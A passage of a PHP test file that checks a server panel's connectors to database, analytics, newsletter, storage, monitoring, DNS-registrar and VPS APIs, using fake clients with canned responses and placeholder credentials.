    $calls = count(array_filter($api->calls, fn ($c) => $c[0] === 'PUT'));
    $said = [($databases->action('allow')->run)($api, $rows[0], ['address' => '198.51.100.7'], []), ($databases->action('allow')->run)($api, $rows[2], ['address' => 'mozart'], [])];
    $check(str_contains($said[0], 'already let in') && str_contains($said[1], 'already accepts any address') && count(array_filter($api->calls, fn ($c) => $c[0] === 'PUT')) === $calls, 'Mario: an address already in, or a database open to any, is left as it is');
    ($databases->action('allow')->run)($api, $rows[1], ['address' => '203.0.113.9'], []);
    $check(($api->sent('PUT', '/databases/blog/access')['json'] ?? null) === ['access' => 'list', 'networks' => [['network' => '203.0.113.9']]], 'Mario: the first address opens a database that was closed, to that address only');
    $fresh = new FakeApi;
    ($databases->action('addresses')->run)($fresh, $rows[0], ['access' => 'list', 'networks' => "198.51.100.7\nmozart"], []);
    $check(($fresh->sent('PUT', '/databases/shop/access')['json']['networks'] ?? null) === [['network' => '198.51.100.7', 'note' => 'Office'], ['network' => '203.0.113.10', 'note' => 'mozart']] && str_contains($threw(fn () => ($databases->action('addresses')->run)($fresh, $rows[0], ['access' => 'list', 'networks' => null], [])) ?? '', 'at least one address'), 'Mario: the whole list of addresses, never an empty one by mistake');
    $out = ($databases->action('who')->run)($api, $rows[0], [], []);
    $check(str_contains((string) $out->data, "198.51.100.7  Office\n2001:db8::/48\n") && str_contains((string) $out->data, 'shop_app  full'), 'Mario: who gets in, and from where');
    ($databases->action('limit')->run)($api, $rows[0], ['max_mb' => null], []);
    $check(($api->sent('PATCH', '/databases/shop')['json'] ?? false) === ['size_limit' => null] && $databases->action('limit')->fields[0]->defaultFor($rows[0]) === 1024, 'Mario: a size limit in MB, and none');
    $out = ($databases->action('copy')->run)($api, $rows[0], ['note' => null, 'keep_days' => 7, 'verify' => false], []);
    $check(($api->sent('POST', '/databases/shop/backups')['json'] ?? null) === ['keep_days' => 7] && $out->poll === '41', 'Mario: a copy goes on in the background, to ask about again');
    $out = ($databases->action('delete')->run)($api, $rows[0], [], []);
    $check($databases->action('delete')->danger && $out->poll === '41', 'Mario: a database deleted after a confirmation, and only once a last copy is made');
    $check($mario->poll($api, '41')->poll === '41' && $mario->poll($api, '41')->data === '12% · Dumping' && $mario->poll($api, '39')->message === 'Mario: Copied, 214 MB' && str_contains($threw(fn () => $mario->poll($api, '40')) ?? '', 'No space left') && $threw(fn () => $mario->poll($api, '../me')) === 'That is not a task of Mario.', 'Mario: how the work goes: still running, done, or why not');
    $copies = $mario->section('copies');
    $scope = ($databases->action('copies')->scope)($rows[0]);
    $cells = $render($copies, $list = ($copies->list)($api, $scope));
    $check($scope === ['database' => 'shop'] && array_column($cells, 'verified') === ['yes', 'no', ''] && array_column($cells, 'expires_at') === ['2027-01-15', 'somebody deletes it', 'somebody deletes it'] && $cells[0]['where'] === 'this server, Backblaze', 'Mario: the copies, where they are, until when, and whether they can be put back');
    $out = ($copies->action('restore')->run)($api, $list[0], [], $scope);
    $check(($api->sent('POST', '/databases/shop/restore')['json'] ?? null) === ['backup_id' => 9] && $copies->action('restore')->danger && $out->poll === '42', 'Mario: a copy put back, after a confirmation');
    $users = $mario->section('users');
    $rows = ($users->list)($api, []);
    $check(array_column($render($users, $rows), 'databases') === ['shop (full)', 'all of them (read)'] && ! $users->action('grant')->appliesTo($rows[1]) && $users->action('unlock')->appliesTo($rows[1]) && ! $users->action('lock')->appliesTo($rows[1]), 'Mario: the users of MariaDB and what each one opens');
    ($users->action('grant')->run)($api, $rows[0], ['database' => 'open', 'scope' => 'append'], []);
    $sent = $api->sent('PUT', '/db-users/shop_app/grants')['json']['databases'] ?? null;
    $check((array) $sent === ['shop' => 'full', 'blog' => 'read', 'open' => 'append'], 'Mario: one more database for a user, the ones it has now kept');
    $closing = new FakeApi(['GET /db-users/shop_app' => ['data' => ['databases' => ['shop' => 'full']]]]);
    ($users->action('grant')->run)($closing, $rows[0], ['database' => 'shop', 'scope' => 'none'], []);
    $check(json_encode($closing->sent('PUT', '/db-users/shop_app/grants')['json'] ?? null) === '{"databases":{}}', 'Mario: the last database taken away is an empty object, not a list');
    $out = ($users->toolbarAction('create')->run)($api, [], ['name' => 'reports', 'database' => 'shop', 'scope' => 'read', 'require_tls' => true], []);
    $check(json_encode($api->sent('POST', '/db-users')['json'] ?? null) === '{"name":"reports","databases":{"shop":"read"},"require_tls":true}' && str_contains((string) $out->data, "DB_DATABASE=shop\nDB_USERNAME=reports\nDB_PASSWORD=\"made once\""), 'Mario: a user for a database that exists, its password shown once');
    $out = ($users->action('password')->run)($api, $rows[0], [], []);
    $check(str_contains((string) $out->data, 'DB_PASSWORD=new-one') && $users->action('password')->confirm !== null, 'Mario: a new password, after saying what it breaks');
    $check(str_contains((string) $out->data, "DB_PASSWORD=new-one\nMYSQL_ATTR_SSL_CA=/etc/ssl/certs/ca-certificates.crt\n") && str_contains((string) $out->data, 'mario-ca.pem'), 'Mario: a user that must come over TLS gets the authority to check with');
    $plain = new FakeApi(['POST /db-users' => ['data' => ['name' => 'plain'], 'connection' => ['host' => 'db.example.com', 'port' => 3306, 'username' => 'plain', 'password' => 'p', 'tls' => false]]]);
    $out = ($users->toolbarAction('create')->run)($plain, [], ['name' => 'plain', 'database' => 'shop', 'scope' => 'full'], []);
    $check(str_contains((string) $out->data, "DB_USERNAME=plain\nDB_PASSWORD=p\n") && ! str_contains((string) $out->data, 'SSL_CA') && ! str_contains((string) $out->data, 'mario-ca.pem'), 'Mario: any other user has no line about it');
    $tasks = $mario->section('tasks');
    $rows = ($tasks->list)($api, ['status' => 'running']);
    $check(($api->sent('GET', '/tasks')['query'] ?? null) === ['status' => 'running', 'per' => 100] && array_column($render($tasks, $rows), 'message') === ['12% · Dumping', 'No space left'] && $tasks->action('cancel')->appliesTo($rows[0]) && ! $tasks->action('cancel')->appliesTo($rows[1]) && ($tasks->action('log')->run)($api, $rows[0], [], [])->data === "Dumping 48 tables\norders", 'Mario: the work in the background, its log, and a stop while it runs');

    $stats = Connectors::make('indiestats');
    $site = ['key' => '1f9e81d5-d8d4-4fe2-95bc-0d7c546d647b', 'name' => 'Shop', 'allowed_domains' => ['example.com', 'www.example.com'], 'created_at' => '2026-12-01T10:00:00Z',
        'tracking' => ['script_url' => 'https://stats.example.com/i/1f9e.js', 'snippet' => '<script async src="https://stats.example.com/i/1f9e.js"></script>'], 'links' => ['self' => 'https://stats.example.com/api/v1/sites/1f9e', 'dashboard' => 'https://stats.example.com/sites/1f9e']];
    $at = '/sites/'.$site['key'];
    $api = new FakeApi([
        'GET /me' => ['data' => ['user' => ['name' => 'Ada'], 'token' => ['name' => 'cipi', 'abilities' => ['stats:read']]]],
        'GET /sites' => fn (array $o) => ($o['query']['page'] ?? 1) === 1 ? ['data' => [$site], 'meta' => ['last_page' => 2, 'total' => 2]] : ['data' => [['key' => 'k2', 'name' => 'Blog'] + $site], 'meta' => ['last_page' => 2, 'total' => 2]],
        'POST /sites' => ['data' => $site],
        "GET {$at}/summary" => ['data' => ['totals' => ['visitors' => 4180, 'pageviews' => 15230, 'avg_duration_seconds' => null, 'outbound_clicks' => 3, 'pages_per_visitor' => 3.6], 'previous' => ['totals' => ['visitors' => 3905, 'pageviews' => 14120]]], 'meta' => ['from' => '2026-11-28', 'to' => '2026-12-28', 'timezone' => 'Europe/Rome']],
        "GET {$at}/realtime" => ['data' => ['active_visitors' => 7, 'pageviews_last_5m' => 12, 'recent' => [['path' => '/checkout', 'country' => 'IT', 'seconds_ago' => 8]]]],
        "GET {$at}/breakdowns/pages" => ['data' => [['value' => '/', 'pageviews' => 20, 'visitors' => 10]]],
        "GET {$at}/breakdowns/countries" => ['data' => [['value' => 'IT', 'label' => 'Italy', 'pageviews' => 20, 'visitors' => 10]]],
        "GET {$at}/goals" => ['data' => [['id' => 4, 'label' => 'Order placed', 'event_name' => 'order', 'conversions' => 9, 'visitors' => 8]]],
    ]);
    $check($base($stats->client(['url' => 'stats.example.com', 'token' => 'x'])) === 'https://stats.example.com/api/v1' && $stats->verify($api) === 'ok · Ada · 2 sites' && str_contains($threw(fn () => $stats->verify(new FakeApi(['GET /me' => ['login' => 'x']]))) ?? '', 'not IndieStats'), 'IndieStats: who the token is and how many sites it sees; another program is not taken for it');
    $sites = $stats->section('sites');
    $rows = ($sites->list)($api, []);
    $check(array_column($rows, 'name') === ['Shop', 'Blog'] && $sites->columns[0]->href($rows[0]) === 'https://stats.example.com/sites/1f9e', 'IndieStats: every page of the sites, each one a link to its statistics');
    $out = ($sites->toolbarAction('create')->run)($api, [], ['name' => 'Shop', 'domains' => "example.com\nwww.example.com"], []);
    $check(($api->sent('POST', '/sites')['json'] ?? null) === ['name' => 'Shop', 'allowed_domains' => ['example.com', 'www.example.com']] && str_contains((string) $out->data, $site['tracking']['snippet']), 'IndieStats: a new site, with the code for its pages');
    $out = ($sites->action('visitors')->run)($api, $rows[0], ['range' => '30d'], []);
    $check(($api->sent('GET', "{$at}/summary")['query'] ?? null) === ['range' => '30d'] && str_contains((string) $out->data, "2026-11-28 – 2026-12-28 (Europe/Rome)\n\nVisitors: 4180  (before: 3905)\n") && str_contains((string) $out->data, "seconds: —\n"), 'IndieStats: the visitors of a period, against the one before');
    $check(str_contains((string) ($sites->action('now')->run)($api, $rows[0], [], [])->data, "Visitors on the site: 7\nPageviews in the last 5 minutes: 12\n\n8s    /checkout  IT"), 'IndieStats: who is there now');
    $lists = $stats->section('breakdown');
    $scope = ($sites->action('breakdown')->scope)($rows[0]);
    $check($scope[$lists->parentLabel] === 'Shop' && $render($lists, ($lists->list)($api, $scope + ['dimension' => 'countries', 'range' => 'today']))[0]['value'] === 'Italy' && $render($lists, ($lists->list)($api, $scope + ['dimension' => '../../me', 'range' => 'x']))[0]['value'] === '/' && ($api->sent('GET', "{$at}/breakdowns/pages")['query']['range'] ?? '') === '7d', 'IndieStats: pages, sources, countries: only the lists and periods its API has');
    $goals = $stats->section('goals');
    ($goals->action('delete')->run)($api, ($goals->list)($api, $scope)[0], [], $scope);
    ($sites->action('delete')->run)($api, $rows[0], [], []);
    $check($api->sent('DELETE', "{$at}/goals/4") !== null && $api->sent('DELETE', $at) !== null && $goals->action('delete')->danger && $sites->action('delete')->danger, 'IndieStats: a goal and a site deleted, after a confirmation');

    $news = Connectors::make('newsletter');
    $message = fn (string $id, string $status, bool $automated = false) => ['id' => $id, 'subject' => 'Sale', 'status' => $status, 'is_automated' => $automated, 'scheduled_at' => '2026-12-30T08:00:00+00:00', 'sent_at' => null];
    $api = new FakeApi([
        'GET /user' => ['id' => 1, 'name' => 'Ada', 'email' => 'ada@example.com'],
        'GET /campaigns' => ['data' => [['id' => 'c1', 'name' => 'Shop news', 'description' => null, 'created_at' => '2026-12-01T10:00:00Z']]],
        'GET /campaigns/c1/messages' => ['data' => [$message('m1', 'draft'), $message('m2', 'sending'), $message('m3', 'paused'), $message('m4', 'sent'), $message('m5', 'ready', true)]],
        'GET /campaigns/c1/messages/m4/report' => ['summary' => ['recipients' => 100, 'sent' => 100, 'failed' => 0, 'delivered' => 98, 'unique_opens' => 40, 'open_rate' => 40.8, 'unique_clicks' => 0, 'click_rate' => null], 'links' => [['url' => 'https://example.com', 'unique' => 12, 'total' => 15]]],
        'GET /campaigns/c1/messages/m1/checklist' => ['blocked' => true, 'items' => [['key' => 'subject', 'level' => 'problem', 'title' => 'No subject.', 'detail' => 'Write one.']]],
        'POST /campaigns/c1/messages/m2/pause' => ['status' => 'paused', 'pending' => 1320],
        'GET /subscribers' => ['data' => [['id' => 's1', 'email' => 'bob@example.org', 'name' => null, 'status' => 'confirmed', 'confirmed_at' => null, 'tags' => [['id' => 't1', 'name' => 'Customers'], ['id' => 't2', 'name' => 'Team']]]]],
        'GET /suppression' => ['suppressed' => true, 'total' => 3],
        'GET /automations' => ['data' => [['id' => 'a1', 'name' => 'Welcome', 'status' => 'active', 'trigger' => 'event', 'trigger_event' => 'order', 'signing_secret' => 'never-shown', 'people' => ['inside' => 14, 'finished' => 790], 'activated_at' => null]]],
        'GET /reports/overview' => ['kpis' => ['emails_sent' => ['value' => 4260, 'previous' => 0], 'open_rate' => ['value' => 43.9, 'previous' => null], 'click_rate' => ['value' => null, 'previous' => null]], 'cohorts' => ['active' => 1490]],
    ]);
    $refused = fn (int $status) => new FakeApi(['GET /user' => ['name' => 'Ada'], 'GET /campaigns' => fn () => throw new ConnectorException('no', $status)]);
    $check($base($news->client(['url' => 'https://newsletter.example.com', 'token' => 'x'])) === 'https://newsletter.example.com/api/v1' && $news->verify($api) === 'ok · Ada · 1 campaign' && $news->verify($refused(403)) === 'ok · Ada · 0 campaigns' && $threw(fn () => $news->verify($refused(404))) === 'no' && str_contains($threw(fn () => $news->verify(new FakeApi(['GET /user' => ['name' => 'Ada']]))) ?? '', 'not Newsletter'), 'Newsletter: who the token is; a role without campaigns has the rest, another program is not taken for it');
    $messages = $news->section('messages');
    $scope = ($news->section('campaigns')->action('messages')->scope)(['id' => 'c1', 'name' => 'Shop news']);
    $rows = ($messages->list)($api, $scope);
    $only = fn (array $row): array => array_values(array_map(fn ($a) => $a->key, array_filter($messages->actions, fn ($a) => $a->appliesTo($row))));
    $check($scope[$messages->parentLabel] === 'Shop news' && array_map($only, $rows) === [['checklist'], ['report', 'pause'], ['report', 'resume'], ['report'], ['report', 'checklist']] && $render($messages, $rows)[0]['scheduled_at'] === '2026-12-30 08:00', 'Newsletter: the messages of a campaign, each with what its status allows');
    $report = (string) ($messages->action('report')->run)($api, $rows[3], [], $scope)->data;
    $check(str_contains($report, "Sent: 100 of 100, 0 failed\nDelivered: 98\nOpened: 40 (40.8%)\nClicked: 0 (—)\n") && str_ends_with($report, '12  https://example.com'), 'Newsletter: the report of a message');
    $check(str_contains((string) ($messages->action('checklist')->run)($api, $rows[0], [], $scope)->data, "does not send it as it is.\n\n[problem] No subject. Write one."), 'Newsletter: what stops a message from being sent');
    $check(($messages->action('pause')->run)($api, $rows[1], [], $scope) === 'Paused: 1320 emails still to go.' && $messages->action('resume')->confirm !== null, 'Newsletter: a sending paused, and gone on with after a confirmation');
    $subscribers = $news->section('subscribers');
    $check(($subscribers->list)($api, ['q' => ' ', 'status' => '', 'tag_id' => '']) === [] && $api->sent('GET', '/subscribers') === null, 'Newsletter: nobody is asked for until a filter is chosen, its API has no pages');
    $rows = ($subscribers->list)($api, ['q' => 'bob', 'status' => '', 'tag_id' => 't1']);
    $check(($api->sent('GET', '/subscribers')['query'] ?? null) === ['q' => 'bob', 'tag_id' => 't1'] && $render($subscribers, $rows)[0]['tags'] === 'Customers, Team' && $subscribers->action('tags')->fields[0]->defaultFor($rows[0]) === ['t1', 't2'], 'Newsletter: subscribers by address and tag');
    ($subscribers->action('block')->run)($api, $rows[0], [], []);
    ($subscribers->action('erase')->run)($api, $rows[0], [], []);
    $check(($api->sent('POST', '/suppression')['json'] ?? null) === ['email' => 'bob@example.org', 'reason' => 'manual'] && ($api->sent('POST', '/subscribers/s1/erase')['json'] ?? null) === ['email' => 'bob@example.org'] && $subscribers->action('block')->danger && $subscribers->action('erase')->danger && $subscribers->action('delete')->danger, 'Newsletter: a person unsubscribed and blocked, or erased, after a confirmation');
    $check(str_contains((string) ($subscribers->toolbarAction('blocked')->run)($api, [], ['email' => 'bob@example.org'], []), 'is on the suppression list'), 'Newsletter: whether an address is blocked');
    $automations = $news->section('automations');
    $cells = $render($automations, $rows = ($automations->list)($api, []));
    $check($cells[0]['trigger'] === 'the event order arrives' && $cells[0]['people.inside'] === '14' && ! str_contains((string) json_encode($cells), 'never-shown') && $automations->action('pause')->appliesTo($rows[0]) && ! $automations->action('activate')->appliesTo($rows[0]), 'Newsletter: the automations, without their signing secret');
    $info = ($news->section('overview')->list)($api, []);
    $check($info['Sent']['Emails'] === 4260 && $info['How people answered']['Opened'] === '43.9%' && $info['How people answered']['Clicked'] === '—' && ($api->sent('GET', '/reports/overview')['query'] ?? null) === ['days' => 30], 'Newsletter: the last 30 days');

    echo "--- Storage: Johnny, Backblaze B2\n";
    $johnny = Connectors::make('johnny');
    $api = new FakeApi(['POST /buckets/provision' => ['bucket' => 'b-1', 'region' => 'garage', 'endpoint' => 'https://s3.example.com', 'path_style' => true, 'credentials' => ['access_key_id' => 'GK1', 'secret_access_key' => 'sec'], 'env' => ['AWS_ACCESS_KEY_ID' => 'GK1', 'AWS_SECRET_ACCESS_KEY' => 'sec', 'AWS_DEFAULT_REGION' => 'garage', 'AWS_ENDPOINT_URL' => 'https://s3.example.com']]]);
    $out = ($johnny->section('buckets')->toolbarAction('provision')->run)($api, [], ['bucket' => null, 'scope' => 'read-write'], []);
    $check(($api->sent('POST', '/buckets/provision')['json'] ?? null) === ['scope' => 'read-write'] && str_contains((string) $out->data, 'AWS_BUCKET=b-1') && str_contains((string) $out->data, 'AWS_ENDPOINT=https://s3.example.com') && str_contains((string) $out->data, 'AWS_USE_PATH_STYLE_ENDPOINT=true'), 'Johnny: bucket and key in one call, the .env Laravel reads');
    ($johnny->section('buckets')->action('quotas')->run)($api, ['name' => 'my.bucket'], ['max_gb' => 10, 'max_objects' => null], []);
    $check(($api->sent('PUT', '/buckets/my.bucket/quotas')['json'] ?? null) === ['max_size' => 10737418240, 'max_objects' => null], 'Johnny: 10 GB of quota are bytes; no object limit is null');
    $b2 = Connectors::make('backblaze');
    $api = new FakeApi(['POST /b2_create_key' => ['applicationKeyId' => 'k1', 'applicationKey' => 'K001sec'], 'POST /b2_list_file_names' => ['files' => [['fileName' => 'img/', 'action' => 'folder'], ['fileName' => 'img/a.png', 'action' => 'upload', 'contentLength' => 10, 'uploadTimestamp' => 1764000000000, 'fileId' => 'f1']]]], ['account' => 'acc', 's3' => 'https://s3.eu-central-003.backblazeb2.com', 'download' => 'https://f003.backblazeb2.com']);
    $out = ($b2->section('buckets')->action('app-key')->run)($api, ['bucketId' => 'bk1', 'bucketName' => 'media'], ['read_only' => true], []);
    $sent = $api->sent('POST', '/b2_create_key')['json'] ?? [];
    $check(($sent['bucketId'] ?? '') === 'bk1' && ! in_array('writeFiles', $sent['capabilities'] ?? [], true) && str_contains((string) $out->data, 'AWS_DEFAULT_REGION=eu-central-003') && str_contains((string) $out->data, 'AWS_ENDPOINT=https://s3.eu-central-003.backblazeb2.com'), 'B2: a read-only key for one bucket, with its S3 endpoint and region');
    $files = ($b2->section('files')->list)($api, ['bucket' => 'media', 'bucketId' => 'bk1', 'prefix' => '']);
    $check(array_column($files, 'kind') === ['folder', 'file'] && $files[1]['id'] === 'f1', 'B2: files folder by folder');

    echo "--- Monitoring and security: Boogle, Sentry, Datadog, Aikido, Hackly\n";
    $api = new FakeApi(['GET /projects/p1' => ['id' => 'p1', 'title' => 'Shop', 'key' => 'PK', 'api_token' => 'TOK']]);
    $api = new class('https://boogle.example.com/api/admin') extends Cipi\Connectors\ApiClient { public function send(string $m, string $p, array $o = []): array { return ['id' => 'p1', 'title' => 'Shop', 'key' => 'PK', 'api_token' => 'TOK']; } };
    $out = (Connectors::make('boogle')->section('projects')->action('env')->run)($api, ['id' => 'p1', 'title' => 'Shop'], [], []);
    $check(str_contains((string) $out->data, 'BOOGLE_KEY=TOK') && str_contains((string) $out->data, 'BOOGLE_PROJECT_KEY=PK') && str_contains((string) $out->data, 'BOOGLE_SERVER=https://boogle.example.com/api/log'), 'Boogle: the client\'s .env, the server at /api/log');
    $api = new FakeApi(['GET /projects' => ['data' => [['id' => 'p1', 'title' => 'Shop', 'key' => 'PK', 'api_token' => 'TOK']], 'next_page_url' => null]]);
    $rows = (Connectors::make('boogle')->section('projects')->list)($api, []);
    $check(! isset($rows[0]['key']) && ! isset($rows[0]['api_token']), 'Boogle: the project keys stay out of the list');
    $api = new FakeApi([], ['org' => 'acme']);
    (Connectors::make('sentry')->section('issues')->action('resolve-next')->run)($api, ['id' => '42', 'status' => 'unresolved'], [], []);
    $check(($api->sent('PUT', '/organizations/acme/issues/42/')['json'] ?? null) === ['status' => 'resolved', 'statusDetails' => ['inNextRelease' => true]], 'Sentry: resolved in the next release');
    $api = new FakeApi([], ['web' => 'https://app.datadoghq.eu']);
    (Connectors::make('datadog')->section('monitors')->action('mute')->run)($api, ['id' => 7], ['for' => '3600', 'message' => null], []);
    $dt = $api->sent('POST', '/api/v2/downtime')['json']['data']['attributes'] ?? [];
    $check(($dt['monitor_identifier'] ?? null) === ['monitor_id' => 7] && isset($dt['schedule']['end']) && ! isset($dt['schedule']['start']), 'Datadog: muted for an hour with a downtime of that monitor');
    $pagesAsked = 0;
    $api = new FakeApi(['GET /open-issue-groups' => function ($o) use (&$pagesAsked) { $pagesAsked++; return $o['query']['page'] === 0 ? array_fill(0, 100, ['id' => 1, 'severity' => 'high']) : [['id' => 2, 'severity' => 'low']]; }]);
    $rows = (Connectors::make('aikido')->section('issues')->list)($api, ['status' => 'snoozed']);
    $check(count($rows) === 101 && $pagesAsked === 2 && $rows[0]['_status'] === 'snoozed' && Connectors::make('aikido')->section('issues')->action('unsnooze')->appliesTo($rows[0]) && ! Connectors::make('aikido')->section('issues')->action('snooze')->appliesTo($rows[0]), 'Aikido: every page until a short one; snoozed issues wake up, open ones snooze');
    $check(Cipi\Connectors\Connectors\Hackly::verification(['domain' => 'example.com', 'verification' => ['host' => '_hackly.example.com', 'value' => 'hk-verify=abc']]) === [['type' => 'TXT', 'name' => '_hackly.example.com', 'content' => 'hk-verify=abc']], 'Hackly: the ownership TXT of a target');

    echo "--- Registrars and VPS: Porkbun, Gandi, Namecheap, Contabo, UpCloud\n";
    $api = new FakeApi(['POST /dns/create/example.com' => ['status' => 'SUCCESS', 'id' => 5], 'POST /dns/retrieve/example.com' => ['status' => 'ERROR', 'message' => 'Domain is not opted in to API access.']], ['apikey' => 'pk1_a', 'secretapikey' => 'sk1_b']);
    $pb = Connectors::make('porkbun')->section('records');
    ($pb->toolbarAction('create')->run)($api, [], ['type' => 'A', 'name' => '@', 'content' => 'mozart', 'ttl' => 300, 'prio' => null], ['domain' => 'example.com']);
    $check(($api->sent('POST', '/dns/create/example.com')['json'] ?? null) === ['apikey' => 'pk1_a', 'secretapikey' => 'sk1_b', 'type' => 'A', 'name' => '', 'content' => '203.0.113.10', 'ttl' => '600'], 'Porkbun: keys in the body, @ is the domain, mozart is its address, TTL 600 at least');
    $check(str_contains((string) $threw(fn () => ($pb->list)($api, ['domain' => 'example.com'])), 'not opted in'), 'Porkbun: a refusal in the answer is said');
    $api = new FakeApi();
    (Connectors::make('gandi')->section('records')->toolbarAction('create')->run)($api, [], ['type' => 'TXT', 'name' => '_dmarc', 'values' => 'v=DMARC1; p=none; rua=mailto:a@example.com,mailto:b@example.com', 'ttl' => 300], ['domain' => 'example.com']);
    $check(($api->sent('POST', '/livedns/domains/example.com/records')['json']['rrset_values'] ?? null) === ['v=DMARC1; p=none; rua=mailto:a@example.com,mailto:b@example.com'], 'Gandi: a TXT with commas stays one value');
    final class FakeNamecheap extends Cipi\Connectors\NamecheapClient
    {
        public array $queries = [];
        protected function raw(string $query): string
        {
            parse_str($query, $q);
            $this->queries[] = $q;
            return match ($q['Command']) {
                'namecheap.domains.dns.getHosts' => '<ApiResponse Status="OK"><CommandResponse><DomainDNSGetHostsResult Domain="example.co.uk" EmailType="FWD"><host HostId="1" Name="@" Type="A" Address="198.51.100.4" MXPref="10" TTL="1800"/><host HostId="2" Name="www" Type="CNAME" Address="example.co.uk." MXPref="10" TTL="1800"/></DomainDNSGetHostsResult></CommandResponse></ApiResponse>',
                'namecheap.domains.dns.setHosts' => '<ApiResponse Status="OK"><CommandResponse/></ApiResponse>',
                default => '<ApiResponse Status="ERROR"><Errors><Error Number="1011150">Parameter RequestIP is invalid</Error></Errors></ApiResponse>',
            };
        }
    }
    $nc = new FakeNamecheap('https://api.namecheap.com', [], ['user' => 'andrea', 'key' => 'k', 'username' => 'andrea', 'ip' => '203.0.113.10']);
    $hosts = Connectors::make('namecheap')->section('hosts');
    ($hosts->action('edit')->run)($nc, ['HostId' => '1'], ['Type' => 'A', 'Name' => '@', 'Address' => 'mozart', 'TTL' => 300, 'MXPref' => 10], ['domain' => 'example.co.uk']);
    $set = end($nc->queries);
    $check($set['SLD'] === 'example' && $set['TLD'] === 'co.uk' && $set['Address1'] === '203.0.113.10' && $set['HostName2'] === 'www' && $set['Address2'] === 'example.co.uk.' && $set['EmailType'] === 'FWD' && $set['ClientIp'] === '203.0.113.10', 'Namecheap: every record written back, the one changed to mozart, mail forwarding kept');
    $check(str_contains((string) $threw(fn () => $nc->command('namecheap.users.getBalances')), '1011150: Parameter RequestIP is invalid'), 'Namecheap: its error number and words');
    $api = new FakeApi();
    (Connectors::make('contabo')->section('instances')->action('shutdown')->run)($api, ['instanceId' => 123, 'status' => 'running'], [], []);
    $check($api->sent('POST', '/compute/instances/123/actions/shutdown') !== null, 'Contabo: shut down an instance');
    $api = new FakeApi();
    (Connectors::make('upcloud')->section('firewall')->toolbarAction('create')->run)($api, [], ['ports' => '22, 53/udp', 'from' => '198.51.100.7'], ['server' => 'u1']);
    $rules = array_values(array_filter($api->calls, fn ($c) => $c[1] === '/server/u1/firewall_rule'));
    $check(count($rules) === 2 && ($rules[0][2]['json']['firewall_rule']['destination_port_start'] ?? null) === '22' && ($rules[1][2]['json']['firewall_rule']['protocol'] ?? null) === 'udp' && ($rules[0][2]['json']['firewall_rule']['source_address_start'] ?? null) === '198.51.100.7', 'UpCloud: "22, 53/udp" from one address, a rule each');

    echo "--- Webdock\n";
    // Webdock, as canned answers: what it goes on with after the answer carries an X-Callback-ID.
    final class FakeWebdock extends Cipi\Connectors\WebdockClient
    {
        public array $calls = [];
        /** @param array<string, string> $callbacks "METHOD path" => the X-Callback-ID of that answer */
        public function __construct(public array $answers = [], public array $callbacks = []) { parent::__construct('https://api.webdock.io/v1'); }
        public function send(string $method, string $path, array $options = []): array
        {
            $bare = explode('?', $path)[0];
            $this->calls[] = [$method, $bare, $options];
            $this->callback = $this->callbacks[$method.' '.$bare] ?? null;
            $a = $this->answers[$method.' '.$bare] ?? [];
            return is_callable($a) ? $a($options) : $a;
        }
        public function sent(string $method, string $bare): ?array { foreach ($this->calls as $c) { if ($c[0] === $method && $c[1] === $bare) { return $c[2]; } } return null; }
        public function count(string $method, string $bare): int { return count(array_filter($this->calls, fn ($c) => $c[0] === $method && $c[1] === $bare)); }
    }
    $wd = Connectors::make('webdock');
    $laptop = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGrq6m0J9g1Yp4bq2H6jX0Zx9v3c5n8LwQ andrea@mac';
    $images = [['slug' => 'webdock-ubuntu-noble-cloud', 'name' => 'Ubuntu Noble', 'webServer' => null, 'phpVersion' => null], ['slug' => 'krellide:webdock-noble-lemp', 'name' => 'Ubuntu Noble LEMP', 'webServer' => 'Nginx', 'phpVersion' => '8.3']];
    $api = new FakeWebdock(['GET /account/accountInformation' => [['companyName' => 'Example ApS', 'userEmail' => 'ops@example.com', 'accountBalance' => '12.50', 'accountBalanceCurrency' => 'EUR']]]);
    $check($wd->verify($api) === 'ok · Example ApS · ops@example.com · balance 12.50 EUR', 'Webdock: the account, as a list of one, its e-mail and balance');
    $servers = $wd->section('servers');
    $api = new FakeWebdock(['GET /servers' => [
        ['slug' => 'mozart', 'name' => 'mozart', 'status' => 'running', 'ipv4' => '203.0.113.10', 'location' => 'dk', 'profile' => 'webdockepyc-bit', 'virtualization' => 'kvm', 'image' => 'webdock-ubuntu-noble-cloud', 'imageData' => ['name' => 'Ubuntu Noble'], 'date' => '2026-12-01 10:00:00'],
        ['slug' => 'old-lxd', 'name' => 'old', 'status' => 'stopped', 'ipv4' => null, 'virtualization' => 'container', 'image' => 'webdock-ubuntu-jammy-cloud'],
    ]]);
    $rows = ($servers->list)($api, []);
    $cells = $render($servers, $rows);
    $check(($api->sent('GET', '/servers')['query']['status'] ?? null) === 'all' && $cells[0]['ipv4'] === '203.0.113.10 → mozart' && $cells[0]['image'] === 'Ubuntu Noble' && $servers->columns[3]->name === 'virtualization' && $servers->columns[3]->color($rows[1]) === 'yellow', 'Webdock servers: every status, the address that is a server of the panel, a legacy container told apart');
    $check($servers->action('start')->appliesTo($rows[1]) && ! $servers->action('start')->appliesTo($rows[0]) && $servers->action('stop')->appliesTo($rows[0]) && $servers->rowId($rows[0]) === 'mozart', 'start a stopped server, stop a running one; a server is its slug');

    $created = fn (array $scripts) => new FakeWebdock([
        'GET /images' => $images,
        'GET /account/publicKeys' => [['id' => 7, 'name' => 'laptop', 'key' => $laptop, 'created' => '2026-11-02']],
        'GET /account/scripts' => $scripts,
        'POST /account/scripts' => ['id' => 42, 'name' => 'Cipi install · laptop'],
        'POST /servers' => ['slug' => 'web-1', 'name' => 'web-1', 'ipv4' => '203.0.113.99', 'status' => 'provisioning'],
    ], ['POST /servers' => 'cb-4711']);
    $api = $created([]);
    $out = ($servers->toolbarAction('create')->run)($api, [], ['name' => 'web-1', 'locationId' => 'dk', 'profileSlug' => 'webdockepyc-bit', 'imageSlug' => 'webdock-ubuntu-noble-cloud', 'cipi' => true, 'key' => '7'], []);
    $script = $api->sent('POST', '/account/scripts')['json'] ?? [];
    $body = $api->sent('POST', '/servers')['json'] ?? [];
    $check($out instanceof Cipi\Connectors\Outcome && $out->poll === 'cb-4711' && str_contains((string) $out->data, 'ssh cipi@203.0.113.99') && ($body['userScriptId'] ?? null) === 42 && ($body['imageSlug'] ?? '') === 'webdock-ubuntu-noble-cloud', 'a new server that installs Cipi: the script of its key, followed by its callback, what to do next');
